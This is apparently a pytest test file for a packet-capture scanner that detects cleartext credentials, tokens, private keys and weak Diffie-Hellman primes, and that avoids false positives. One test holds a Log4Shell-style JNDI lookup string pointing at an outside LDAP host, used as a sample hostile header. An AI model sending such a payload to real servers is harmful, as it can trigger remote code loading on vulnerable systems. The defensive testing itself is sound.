"""Values that look like a leaked secret or weak key in real traffic but are not one.

Each case comes from reading a random samples of capture findings that were called exploitable.
"""
from __future__ import annotations

import base64
import json

import pytest
from test_foreign_captures import A, B, raw_pcap, reasons, scan, talk, udp

P512 = 2**512 - 569  # the largest prime below 2**512


def exchange(request: str, answer: str = "", port: int = 80) -> bytes:
    reply = f"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n{answer}\r\n"
    return talk(("c", request.encode()), ("s", reply.encode()), port=port).write()


def get(path: str, header: str = "") -> str:
    return f"GET {path} HTTP/1.1\r\nHost: a.example\r\n{header}\r\n"


def jwt(claims: dict) -> str:
    parts = (json.dumps(x).encode() for x in ({"alg": "HS256", "typ": "JWT"}, claims))
    return ".".join(base64.urlsafe_b64encode(p).decode().rstrip("=") for p in parts) + "." + "A" * 43


@pytest.mark.parametrize(("path", "found"), [
    ("/ad?p=11&aid=502959", False), ("/dis?p=23735&cb=38841000285", False),
    (f"/kx?p={2**512 - 1}&g=2", False), (f"/kx?p={P512}&g=2", True),
    (f"/kx?p={2**2203 - 1}&g=2", False)])
def test_only_a_real_modulus_is_a_diffie_hellman_prime(tmp_path, path, found) -> None:
    assert ("DH_PRIME_BELOW_2048" in reasons(scan(tmp_path, exchange(get(path))))) is found


@pytest.mark.parametrize(("request_header", "answer", "expected"), [
    ("", f"Set-Cookie: d2517={jwt({'data': 'streams'})}\r\n", "JWT_WITHOUT_IDENTITY_IN_CLEARTEXT"),
    ("", f"Set-Cookie: s={jwt({'user_id': 7})}\r\n", "JWT_BEARER_TOKEN_IN_CLEARTEXT"),
    (f"Authorization: Bearer {jwt({'data': 'x'})}\r\n", "", "JWT_BEARER_TOKEN_IN_CLEARTEXT")])
def test_a_token_counts_when_it_opens_something(tmp_path, request_header, answer, expected) -> None:
    found = reasons(scan(tmp_path, exchange(get("/", request_header), answer)))
    assert {r for r in found if r.startswith("JWT_")} == {expected}


@pytest.mark.parametrize(("value", "found"), [("Og==", False), ("Ym9iOg==", True)])
def test_empty_basic_credentials(tmp_path, value, found) -> None:
    result = scan(tmp_path, exchange(get("/", f"Authorization: Basic {value}\r\n")))
    assert ("HTTP_BASIC_AUTH_CLEARTEXT" in reasons(result)) is found


def test_value_called_key_in_a_url_is_a_question(tmp_path) -> None:
    found = reasons(scan(tmp_path, exchange(get("/?key=" + "0a1b2c3d" * 8))))
    assert "VALUE_NAMED_KEY_IN_URL" in found
    assert not any(r.startswith("RAW_SYMMETRIC_KEY") for r in found)


@pytest.mark.parametrize(("kind", "expected"), [
    (b"\xa0", "SNMP_COMMUNITY_WITHOUT_ANSWER"), (b"\xa7", "SNMP_TRAP_COMMUNITY_CLEARTEXT")])
def test_trap_community_does_not_show_access(tmp_path, kind, expected) -> None:
    body = b"\x02\x01\x01\x04\x06Canary" + kind + b"\x02\x30\x00"
    packet = udp(A, 50000, B, 162, b"\x30" + bytes([len(body)]) + body)
    assert reasons(scan(tmp_path, raw_pcap([packet]), "a.pcap")) == {expected}


@pytest.mark.parametrize(("answered", "community", "expected"), [
    (True, b"public", "SNMP_COMMUNITY_CLEARTEXT"),
    (False, b"public", "SNMP_DEFAULT_COMMUNITY_WITHOUT_ANSWER"),
    (False, b"Canary", "SNMP_COMMUNITY_WITHOUT_ANSWER")])
def test_default_community_needs_an_answer(tmp_path, answered, community, expected) -> None:
    def message(kind: bytes) -> bytes:
        body = b"\x02\x01\x01\x04\x06" + community + kind + b"\x0b" + (
            b"\x02\x01\x01\x02\x01\x00\x02\x01\x00\x30\x00")
        return b"\x30" + bytes([len(body)]) + body
    packets = [udp(A, 50000, B, 161, message(b"\xa0"))]
    if answered:
        packets.append(udp(B, 161, A, 50000, message(b"\xa2")))
    assert reasons(scan(tmp_path, raw_pcap(packets), "a.pcap")) == {expected}


FTP = (("s", b"220 hi\r\n"), ("c", b"USER bob\r\n"), ("s", b"331 pw\r\n"), ("c", b"PASS Canary1\r\n"))
SMTP = (("s", b"220 hi\r\n"), ("c", b"AUTH LOGIN\r\n"), ("s", b"334 VXNlcg==\r\n"),
        ("c", b"Ym9iYm9i\r\n"), ("s", b"334 UGFzcw==\r\n"), ("c", b"Q2FuYXJ5MQ==\r\n"))
BASIC = (("c", b"GET / HTTP/1.1\r\nHost: a\r\nAuthorization: Basic Ym9iOkNhbmFyeQ==\r\n\r\n"),)
IMAP = (("s", b"* OK hi\r\n"), ("c", b"a1 LOGIN bob Canary1\r\n"))
SOCKS = (("c", b"\x05\x01\x02"), ("s", b"\x05\x02"), ("c", b"\x01\x03bob\x06Canary"))


@pytest.mark.parametrize(("port", "sent", "accepted", "refused"), [
    (21, FTP, b"230 in\r\n", b"530 no\r\n"), (25, SMTP, b"235 ok\r\n", b"535 5.7.8 no\r\n"),
    (80, BASIC, b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n",
     b"HTTP/1.1 401 Unauthorized\r\nContent-Length: 0\r\n\r\n"),
    (143, IMAP, b"a1 OK in\r\n", b"a1 NO [AUTHENTICATIONFAILED] no\r\n"),
    (1080, SOCKS, b"\x01\x00", b"\x01\x01")])
def test_a_password_the_server_refused_opens_nothing(
        tmp_path, port, sent, accepted, refused) -> None:
    good = scan(tmp_path, talk(*sent, ("s", accepted), port=port).write())
    assert "PASSWORD_REFUSED_BY_SERVER" not in reasons(good) and reasons(good)
    bad = scan(tmp_path, talk(*sent, ("s", refused), port=port).write())
    assert reasons(bad) == {"PASSWORD_REFUSED_BY_SERVER"}
    silent = scan(tmp_path, talk(*sent, port=port).write())
    assert reasons(silent) == reasons(good)  # no answer in the capture: the password still counts


@pytest.mark.parametrize(("ending", "refused"), [
    (b"Login incorrect\r\nlogin: ", True), (b"Authorization failed after 3 tries\r\n", True),
    (b"Login incorrect\r\nlogin: bob\r\nPassword: ", True),
    (b"\r\nPassword: \r\nPassword: \r\n% Bad passwords\r\n", True), (b"\r\nPassword: ", True), (b"\r\nLogin: ", True), (b"\r\n", False),
    (b"\r\nrouter>enable\r\nPassword: ", False),
    (b"Login incorrect\r\nlogin: bob\r\nPassword: \r\nLast login: Mon\r\n$ ", False),
    (b"Welcome\r\n$ ", False)])
def test_telnet_session_counts_unless_every_try_failed(tmp_path, ending, refused) -> None:
    out = talk(("s", b"\xff\xfd\x18login: "), ("c", b"bob\r\n"), ("s", b"Password: "),
               ("c", b"Canary1\r\n"), ("s", ending), port=23)
    found = reasons(scan(tmp_path, out.write()))
    assert ("PASSWORD_REFUSED_BY_SERVER" in found) is refused


def test_damaged_vrrp_password(tmp_path) -> None:
    for password, found in ((b"Canary\0\0", True), (b"\xe3\x7f\x01\0\0\0\0\0", False)):
        packet = bytearray(udp(A, 1, B, 1, b""))[:20]
        packet[9] = 112
        body = b"\x21\x01\x64\x01\x01\x01\0\0" + bytes([10, 0, 0, 1]) + password
        packet[2:4] = (20 + len(body)).to_bytes(2, "big")
        result = scan(tmp_path, raw_pcap([bytes(packet) + body]), "a.pcap")
        assert ("VRRP_PASSWORD_CLEARTEXT" in reasons(result)) is found


PEM_LINE = b"Q2FuYXJ5" * 8


@pytest.mark.parametrize(("body", "found"), [
    (b"-----BEGIN RSA PRIVATE KEY-----\n" + PEM_LINE + b"\n", True),
    (b'{"pem": "-----BEGIN PRIVATE KEY-----\\n' + PEM_LINE + b'\\n"}', True),
    (b"-----BEGIN RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,00\n\n"
     + PEM_LINE, True),
    ((b'var a="-----BEGIN RSA PRIVATE KEY-----\\n";return a+=this.wordwrap(this.getKey())+"\\n",'
     b'a+="-----END RSA PRIVATE KEY-----"'), False)])
def test_pem_header_in_program_code(tmp_path, body, found) -> None:
    reply = b"HTTP/1.1 200 OK\r\nContent-Length: %d\r\n\r\n" % len(body) + body
    result = scan(tmp_path, talk(("c", b"GET /a HTTP/1.1\r\nHost: a\r\n\r\n"), ("s", reply), port=80).write())
    assert any(r.startswith("PRIVATE_KEY_PEM") for r in reasons(result)) is found


@pytest.mark.parametrize(("value", "found"), [
    (b"Bearer mF_9.B5f-4.1JqM", True), (b"Bearer 1|laravelToken99", True),
    (b"Bearer ${jndi:ldap://192.0.2.1/a}", False), (b"Basic ${jndi:ldap://192.0.2.1/a}", False),
    (b"Bearer undefined", False), (b"Bearer", False), (b"Bearer ", False)])
def test_attack_string_is_no_credential(tmp_path, value, found) -> None:
    request = b"GET /a HTTP/1.1\r\nHost: a\r\nAuthorization: " + value + b"\r\n\r\n"
    assert bool(reasons(scan(tmp_path, talk(("c", request), port=80).write()))) is found


def test_short_answer_that_names_a_wrong_password(tmp_path) -> None:
    ask = b"GET /update?id=a&password=Canary12 HTTP/1.1\r\nHost: a\r\n\r\n"
    for text, refused in ((b"Password or id are incorrect", True), (b'{"error":"invalid_login"}', True),
                          (b"stored, thank you", False)):
        reply = b"HTTP/1.1 200 OK\r\nContent-Length: %d\r\n\r\n" % len(text) + text
        found = reasons(scan(tmp_path, talk(("c", ask), ("s", reply), port=80).write()))
        assert ("PASSWORD_REFUSED_BY_SERVER" in found) is refused, found


@pytest.mark.parametrize(("path", "status", "refused"), [
    (b"/login", b"401 Unauthorized", True), (b"/login", b"200 OK", False),
    (b"/blog/wp-login.php", b"200 OK", True), (b"/blog/wp-login.php", b"302 Found", False)])
def test_login_form_the_server_refused(tmp_path, path, status, refused) -> None:
    body = b"log=bob&pwd=Canary12"
    request = (b"POST " + path + b" HTTP/1.1\r\nHost: a\r\nContent-Type: "
               b"application/x-www-form-urlencoded\r\nContent-Length: %d\r\n\r\n" % len(body) + body)
    reply = b"HTTP/1.1 " + status + b"\r\nContent-Length: 0\r\n\r\n"
    found = reasons(scan(tmp_path, talk(("c", request), ("s", reply), port=80).write()))
    assert found == {"PASSWORD_REFUSED_BY_SERVER" if refused
                     else "CREDENTIAL_FIELD_IN_CLEARTEXT_MESSAGE"}
